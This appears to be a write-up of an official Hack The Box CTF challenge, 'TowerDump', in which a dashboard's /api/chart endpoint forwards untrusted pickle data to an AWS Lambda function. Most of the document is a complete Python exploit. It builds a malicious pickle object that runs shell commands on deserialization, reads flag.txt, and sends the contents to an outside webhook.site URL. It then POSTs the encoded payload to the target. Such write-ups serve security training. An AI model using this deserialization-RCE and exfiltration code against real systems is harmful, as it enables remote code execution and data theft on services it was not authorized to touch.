# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CA9610DA838FE502`
> Repository: hackthebox/business-ctf-2025
> Original path: cloud/TowerDump/README.md
> Source: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/cloud/TowerDump/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Business CTF 2025
**Difficulty:** 

## Description

TowerDump 13th May 2025 Prepared By: endoffile Challenge Author: endoffile Difficulty: Easy Classification: Official

## Concept

In ./src/dashboard/app.py, we identified an /api/chart API endpoint that functions as a proxy to an AWS Lambda function. Further inspection of the Lambda function revealed that it accepts chart data in Python's pickle format. This is particularly concerning because Python's pickle module is known for its security vulnerabilities during deserialization. When the data source is compromised, pickle can be exploited to execute arbitrary code during the deserialization process.

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic AWS Lambda knowledge
- Python code injection techniques
- Basic web application testing
- Understanding of serverless security

## Tools

gobuster, python, file, git

## Phases

### exploitation: Full Exploit

The exploit code leverages Python's pickle deserialization vulnerability to achieve remote code execution on the Lambda function. Here's a breakdown of how it works: The code uses Python's pickle module to create a malicious serialized payload that will execute arbitrary commands when deserialized A webhook URL is defined to receive the exfiltrated flag data The exploit consists of several key components: A malicious Python class PickleRCE that executes shell commands when deserialized Functions

```python
import pickle
import base64
import urllib.request
import json
from datetime import datetime, timedelta

# AWS Credentials obtained from git repository
WEBHOOK_URL = "https://webhook.site/d1709498-fd25-47e0-a84b-feb12f4664aa"

base_url = "http://localhost"

# Malicious Python code to be executed on target
# This code reads the flag file and sends its content to our webhook
rce_code = '''
import json,urllib.request,subprocess;
data=subprocess.check_output(["cat", "flag.txt"]).decode();
urllib.request.urlopen("WEBHOOK_URL",data=data.encode("utf-8"));
'''.replace("\n", "").replace("WEBHOOK_URL", WEBHOOK_URL)

# Pickle exploitation class
class PickleRCE(object):
    def __reduce__(self):
        import os
        return (os.system,(f"python3 -c '{rce_code}'",))

def create_payload():
    """
    Create and encode the pickled payload
    """
    try:
        # Create the pickled object
        pickled_obj = pickle.dumps(PickleRCE())
        # Encode to base64
        encoded_payload = base64.b64encode(pickled_obj).decode('utf-8')
        return encoded_payload
    except Exception as e:
        print(f"[-] Error creating payload: {str(e)}")
        return None

def send_pickled_payload():
    """
    Send the pickled payload to the Lambda function in JSON format
    """
    try:
        # Create the payload
        payload = create_payload()
        if not payload:
            return

        # Prepare the request
        url = f"{base_url}/api/chart"
        headers = {
            'Content-Type': 'application/json',
            'X-Pickled': 'true'
        }

        # Create JSON payload with pickled data
        json_payload = {
            "data": payload,
            "pickled": True,
            "labels": ["00:00", "01:00"],
            "values": [1.0, 2.0]
        }

        # Convert JSON payload to bytes
        payload_bytes = json.dumps(json_payload).encode('utf-8')

        print("[+] Sending pickled payload to Lambda function...")
        print(f"[+] Target URL: {url}")
        print(f"[+] Headers: {headers}")
        print(f"[+] Payload length: {len(payload_bytes)} bytes")

        # Create and send the request
        req = urllib.request.Request(
            url=url,
            data=payload_bytes,
            headers=headers,
            method='POST'
        )

        try:
            # Send request and get response
            response = urllib.request.urlopen(req)
            print(f"[+] Response Status: {response.status}")
            response_data = response.read().decode('utf-8')
            print(f"[+] Response: {response_data}")
        except urllib.error.HTTPError as e:
            if e.code == 500:
                print("[+] Received status code 500 - This might indicate successful RCE!")
                print("[+] Check your webhook for the flag...")

    except Exception as e:
        print(f"[-] Error sending payload: {str(e)}")

def main():
    print("[*] Starting Lambda RCE Exploit")
    print(f"[*] Target URL: {base_url}/prod/chart")
    print(f"[*] Webhook URL: {WEBHOOK_URL}")
    print("[*] Generated pickled payload")

    # Send the payload
    send_pickled_payload()
if __name__ == "__main__":
    main()
```

## Source

- Repository: `hackthebox/business-ctf-2025`
- Path: `cloud/TowerDump/README.md`
- Commit: `2fe100549cd0f344d2fd4bb055fb4df0679aecec`
- URL: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/cloud/TowerDump/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
